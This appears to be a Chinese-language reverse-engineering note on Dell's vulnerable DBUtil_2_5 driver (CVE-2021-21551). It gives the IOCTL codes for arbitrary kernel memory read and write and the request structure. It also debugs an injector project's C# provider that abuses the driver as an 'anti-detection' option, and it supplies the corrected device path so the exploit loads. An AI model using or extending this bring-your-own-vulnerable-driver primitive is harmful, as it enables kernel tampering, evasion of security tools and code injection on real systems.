# DellDBUtil.sys 逆向 — 源码级伪代码

> CVE-2021-36276 / CVE-2021-21551 · Dell DBUtilDrv2 驱动
> 原始文件：`receipt-cpp/resources/DellDBUtil.sys`（24952 字节）
> ImageBase: 0x140000000 · EntryPoint: 0x24e0 · Subsystem: NT native · 框架：**WDF（KMDF）**

## 一、PE 概览与导入表

```
ntoskrnl.exe:
  MmMapIoSpace, MmUnmapIoSpace, MmGetPhysicalAddress
  RtlInitUnicodeString
WppRecorder.sys: （WPP 日志）
WDFLDR.SYS:
  WdfVersionBind, WdfVersionBindClass, WdfVersionUnbind, WdfVersionUnbindClass
```

**关键特征**：Dell 是 **WDF（KMDF）框架驱动**，不是传统 WDM。设备名由 WDF 框架注册（非直接 IoCreateDevice）。

## 二、设备名（已确认）— **这是关键 bug 所在**

```
utf16le 字符串（PAGE 节）:
  \Device\DBUtil_2_5       (0x1400068c0)   ← 设备对象
  \DosDevices\DBUtil_2_5   (0x1400068f0)   ← 符号链接
```

用户态应打开 `\\.\DBUtil_2_5`。

### ❌ 确定的 bug

C# 端 `DellDBUtilProvider.cs` 当前写的是：
```csharp
protected override string[] DevicePaths => new[] { "\\\\.\\DBUtilDrv2", "\\\\.\\DBUtil_2_3" };
```

但真实设备名是 **`DBUtil_2_5`**（不是 `DBUtilDrv2`，也不是 `DBUtil_2_3`）。

**后果**：
- `CreateFile("\\\\.\\DBUtilDrv2")` → 失败（设备不存在）
- `CreateFile("\\\\.\\DBUtil_2_3")` → 失败（设备不存在）
- → Dell provider **永远加载失败**，回退链少一个抗检测选项。

## 三、DriverEntry 反汇编还原（0x1400024e0）

```c
NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
    // WDF 驱动标准入口
    WDF_DRIVER_CONFIG config;
    WDF_DRIVER_CONFIG_INIT(&config, EvtDeviceAdd);  // 设备添加回调

    NTSTATUS st = WdfDriverCreate(DriverObject, RegistryPath,
                                  WDF_NO_OBJECT_ATTRIBUTES, &config, WDF_NO_HANDLE);
    return st;
}
```

设备名在 `EvtDeviceAdd`（WDF 的 `WdfDeviceCreate`）里以 `\Device\DBUtil_2_5` 注册。

## 四、IOCTL 分发表（0x140001440 起）— 已确认

```c
NTSTATUS EvtDeviceControl(WDFDEVICE device, WDFREQUEST request, ...)
{
    ULONG ioctl = ...;  // 从请求提取

    switch (ioctl) {
    case 0x9B0C1EC4:  // READVM  —— 读任意内存 → 0x140001603
        break;
    case 0x9B0C1EC8:  // WRITEVM —— 写任意内存 → 0x1400015be
        break;
    case 0x9B0C1ECC:  // 其他 → 0x14000157b
        break;
    case 0x9B0C1F00:  // MMIO 相关 → 0x140001538
        break;
    case 0x9B0C1F04:  // MMIO 相关 → 0x1400014f5
        break;
    case 0x9B0C1F08:  // MMIO 相关 → 0x140001497
        break;
    }
}
```

**反汇编证据**：
```
0x140001453  cmp edi, 0x9b0c1ec4   ; READVM
0x14000145f  cmp edi, 0x9b0c1ec8   ; WRITEVM
0x14000146b  cmp edi, 0x9b0c1ecc
0x140001477  cmp edi, 0x9b0c1f00
0x140001483  cmp edi, 0x9b0c1f04
0x14000148b  cmp edi, 0x9b0c1f08
```

C# 端 `0x9B0C1EC4`（读）/ `0x9B0C1EC8`（写）**匹配 ✅**。

## 五、读写协议（24 字节头 + 数据负载）

C# 端 `DellDBUtilProvider` 的请求结构：
```
offset 0x00: ULONG64 Unused         = 0xDEADBEEF
offset 0x08: ULONG64 VirtualAddress = addr
offset 0x10: ULONG64 Offset         = 0
offset 0x18: 数据负载（size 字节）
```

驱动内部通过 CR3 上下文切换 + memmove 实现任意读写，天然绕只读页保护。

## 六、总结

| 项目 | 结论 |
|------|------|
| 设备名 | ❌ **代码写错**：应 `\\.\DBUtil_2_5`，代码写 `DBUtilDrv2`/`DBUtil_2_3` |
| IOCTL | 0x9B0C1EC4 读 / 0x9B0C1EC8 写，匹配 ✅ |
| 请求结构 | 24 字节头 + 负载，匹配 ✅ |

## 七、修复建议（不碰二进制）

修改 `injector-gui/DellDBUtilProvider.cs`：
```csharp
protected override string[] DevicePaths => new[] { "\\\\.\\DBUtil_2_5" };
```
（可保留旧名 `DBUtilDrv2`、`DBUtil_2_3` 作候选兼容不同版本，但必须把 `DBUtil_2_5` 放第一位。）

同步检查 `receipt-cpp` 端对应的 Dell provider（如存在同样设备名问题，一并修正）。
